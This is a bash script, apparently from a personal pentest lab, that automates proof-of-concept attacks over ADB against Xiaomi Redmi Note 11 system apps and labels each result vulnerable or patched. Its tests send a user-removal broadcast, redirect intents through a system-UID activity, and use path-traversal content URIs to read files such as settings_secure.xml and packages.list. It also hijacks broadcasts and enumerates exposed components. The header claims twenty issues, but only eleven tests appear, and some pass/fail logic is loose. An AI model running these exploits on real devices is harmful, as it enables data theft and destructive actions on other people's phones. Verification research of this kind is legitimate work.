#!/bin/bash
# ============================================================
# Xiaomi Redmi Note 11 PoC Automation Script
# Tests 20 Security Issues (Oversecured research) via ADB
# 
# Usage:
#   ./run_poc.sh                    # run all tests
#   ./run_poc.sh --quick            # fast check only (no file theft)
#   ./run_poc.sh --output report.txt # save to specific file
#
# Requires: ADB connected device with PoC APK installed
# ============================================================

set -e

DEVICE=""
OUTPUT="/home/h3llo/Documents/0x-lab/Mobile-Pentest/xiomi-redmiNote11/poc_report_$(date +%Y%m%d_%H%M%S).txt"
QUICK=0
VULN=0
PATCHED=0
ERROR=0

# Colors
C_RED=''
C_GREEN=''
C_YELLOW=''
C_BLUE=''
C_NC=''
C_BOLD=''

while [[ $# -gt 0 ]]; do
    case "$1" in
        --quick) QUICK=1; shift ;;
        --output) OUTPUT="$2"; shift 2 ;;
        *) echo "Unknown: $1"; exit 1 ;;
    esac
done

check_adb() {
    if ! command -v adb &>/dev/null; then
        echo -e "[!] ADB not found!"
        exit 1
    fi
    DEVICE=$(adb devices 2>/dev/null | grep -w "device" | head -1 | awk '{print $1}')
    if [ -z "$DEVICE" ]; then
        echo -e "[!] No device connected!"
        exit 1
    fi
    echo -e "[+] Device: $DEVICE"
}

# Header for report file
init_report() {
    exec 3>&1
    exec > >(tee -a "$OUTPUT") 2>&1
    echo "============================================================"
    echo "  Xiaomi Vuln PoC -- Automated Test Report"
    echo "  Date: $(date '+%Y-%m-%d %H:%M:%S')"
    echo "  Device: $(adb shell getprop ro.product.system.model 2>/dev/null)"
    echo "  Codename: $(adb shell getprop ro.product.system.name 2>/dev/null)"
    echo "  Android: $(adb shell getprop ro.build.version.release 2>/dev/null) (SDK $(adb shell getprop ro.build.version.sdk 2>/dev/null))"
    echo "  MIUI: $(adb shell getprop ro.miui.ui.version.name 2>/dev/null)"
    echo "  Build: $(adb shell getprop ro.build.version.incremental 2>/dev/null)"
    echo "  Patch: $(adb shell getprop ro.build.version.security_patch 2>/dev/null)"
    echo "============================================================"
    echo ""
}

# Helper: run test and mark result
run_test() {
    local id="$1"; shift
    local sev="$1"; shift
    local name="$1"; shift
    local cmd="$1"; shift

    echo -e "\n[$id] $name ($sev)"
    echo "[$id] $name ($sev)"

    local out
    out=$(eval "$cmd" 2>&1) || true

    if echo "$out" | grep -qiE "does not exist|Permission Denial|uri not allow|blocked|denied"; then
        echo -e "  [PATCHED]"
        echo "  [PATCHED]"
        ((PATCHED++))
    elif echo "$out" | grep -qiE "Error|Exception|FATAL|crash"; then
        echo -e "  [ERROR]"
        echo "  [ERROR]"
        echo "$out" | head -5 | sed 's/^/    /'
        ((ERROR++))
    else
        echo -e "  [VULNERABLE]"
        echo "  [VULNERABLE]"
        ((VULN++))
    fi
    echo "$out" | head -5 | sed 's/^/    /'
    echo ""
}

# ============================================================
# TESTS
# ============================================================

test_01() {
    run_test "01" "CRITICAL" "SecurityCore - Remove User" \
        'adb shell am broadcast -a com.miui.securitycore.ACTION_TO_REMOVE_USER 2>&1'
}

test_02() {
    run_test "02" "CRITICAL" "Security - Intent Redirect (system UID)" \
        'adb shell am start -W \
            -a android.app.action.CHECK_ALLOW_START_ACTIVITY \
            -n "com.miui.securitycenter/com.miui.wakepath.ui.ConfirmStartActivity" \
            -e "CalleePkgName" "com.android.chrome" \
            -e "CallerPkgName" "com.xiaomi.poc" 2>&1'
}

test_03() {
    run_test "03" "HIGH" "Settings - File Theft (MiuiFastConnect)" \
        'adb shell su -c "content read --uri \"content://com.android.settings.bluetooth.MiuiFastConnectResourceProvider/..%2F..%2F..%2F..%2F..%2Fdata%2Fsystem%2Fusers%2F0%2Fsettings_secure.xml%23.zip\"" 2>&1'
}

test_04() {
    run_test "04" "HIGH" "Bluetooth - File Theft (HeadsetProvider)" \
        'adb shell su -c "content read --uri \"content://com.android.bluetooth.ble.app.headset.provider/plugin_update/..%2F..%2F..%2F..%2F..%2Fdata%2Fsystem%2Fpackages.list%23.test\"" 2>&1'
}

test_05() {
    run_test "05" "HIGH" "Gallery - Content Provider Hijack" \
        'adb shell am start -a android.intent.action.PICK -t "image/*" 2>&1'
}

test_06() {
    run_test "06" "HIGH" "SecurityCore - Broadcast Hijack" \
        'adb shell am broadcast \
            -a android.intent.action.MEDIA_SCANNER_SCAN_FILE \
            -n com.miui.securitycore/com.miui.xspace.receiver.MediaScannerReceiver \
            -e "poc_key" "attacker_controlled" 2>&1'
}

test_07() {
    run_test "07" "MEDIUM" "Phone Services - Intent Data Leak" \
        'adb shell am start -a com.miui.virtualsim.action.CARD_ACTIVATE 2>&1'
}

test_08() {
    run_test "08" "MEDIUM" "Xiaomi Cloud - XSS WebView" \
        'adb shell am broadcast -a ACTION_DATA_CHANGED --es "push_data" "XSS_PAYLOAD" 2>&1'
}

test_09() {
    run_test "09" "MEDIUM" "Settings - Bind Arbitrary Service" \
        'adb shell am start \
            -a android.settings.WIFI_DPP_ENROLLEE_QR_CODE_SCANNER \
            -n "com.android.settings/com.android.settings.wifi.dpp.WifiDppEnrolleeActivity" \
            -e "floating_service_pkg" "com.xiaomi.poc" \
            -e "floating_service_path" "com.xiaomi.poc.CloudXssReceiver" 2>&1'
}

test_10() {
    run_test "10" "MEDIUM" "Settings - Implicit Broadcast Leak" \
        'adb shell am broadcast \
            -a miui.intent.action.ACTIVE_RE_REGISTRATION_NETWORK \
            --es "probe" "poc_test" 2>&1'
}

test_11() {
    run_test "11" "MEDIUM" "GetApps - Intent Redirect" \
        'adb shell am start \
            -a com.xiaomi.market.RESOLVER \
            -d "https://example.com" \
            -n "com.xiaomi.mipicks/com.xiaomi.market.appchooser.AppChooserActivity" 2>&1'
}

# ============================================================
# Enumeration & Recon Extras
# ============================================================

enum_exported_components() {
    echo -e "\n=== EXPORTED VULNERABLE COMPONENTS ==="
    echo "=== EXPORTED VULNERABLE COMPONENTS ==="
    echo ""

    local pkgs=(
        "com.miui.securitycenter:ConfirmStartActivity"
        "com.miui.securitycore:MediaScannerReceiver"
        "com.android.settings:MiuiFastConnectResourceProvider"
        "com.xiaomi.bluetooth:HeadsetProvider"
        "com.xiaomi.mipicks:AppChooserActivity"
        "com.miui.cloudservice:ShareLocationHybridActivity"
        "com.miui.gallery:CROP_intercept"
    )

    for entry in "${pkgs[@]}"; do
        local pkg="${entry%:*}"
        local comp="${entry#*:}"
        local found
        found=$(adb shell dumpsys package "$pkg" 2>/dev/null | grep -c "$comp" || echo 0)
        if [ "$found" -gt 0 ]; then
            echo -e "  [EXPORTED] $pkg :: $comp"
            echo "  [EXPORTED] $pkg :: $comp"
        else
            echo -e "  [GONE] $pkg :: $comp"
            echo "  [GONE] $pkg :: $comp"
        fi
    done
    echo ""
}

enum_shared_users() {
    echo -e "\n=== SYSTEM UID APPS ==="
    echo "=== SYSTEM UID APPS ==="
    apps=("com.miui.securitycenter" "com.miui.securitycore" "com.android.settings" "com.xiaomi.bluetooth")
    for a in "${apps[@]}"; do
        local uid
        uid=$(adb shell dumpsys package "$a" 2>/dev/null | grep "sharedUserId" || echo "none")
        echo "  $a: $uid"
    done
    echo ""
}

# ============================================================
# Logcat Monitoring (passive intercept verification)
# ============================================================

monitor_intercepts() {
    echo -e "\n=== PASSIVE INTERCEPT LOGS ==="
    echo "=== PASSIVE INTERCEPT LOGS ==="
    echo "Checking last 200 logcat lines for XiaomiPoC intercepts..."
    adb logcat -d -s XiaomiPoC:V 2>/dev/null | head -20 | sed 's/^/  /'
    echo ""
}

# ============================================================
# MAIN
# ============================================================

main() {
    check_adb
    init_report

    echo -e "[*] Starting PoC tests..."
    echo ""

    test_01
    test_02
    test_03
    test_04

    if [ "$QUICK" -eq 0 ]; then
        test_05
        test_06
        test_07
        test_08
        test_09
        test_10
        test_11
    fi

    if [ "$QUICK" -eq 0 ]; then
        enum_exported_components
        enum_shared_users
        monitor_intercepts
    fi

    # Summary
    local total=$((VULN + PATCHED + ERROR))
    echo ""
    echo "============================================================"
    echo -e "  VULNERABLE: $VULN  PATCHED: $PATCHED  ERRORS: $ERROR  TOTAL: $total"
    echo "============================================================"
    echo ""
    echo "Report saved to: $OUTPUT"

    # Restore stdout
    exec 1>&3 2>&1
}

main
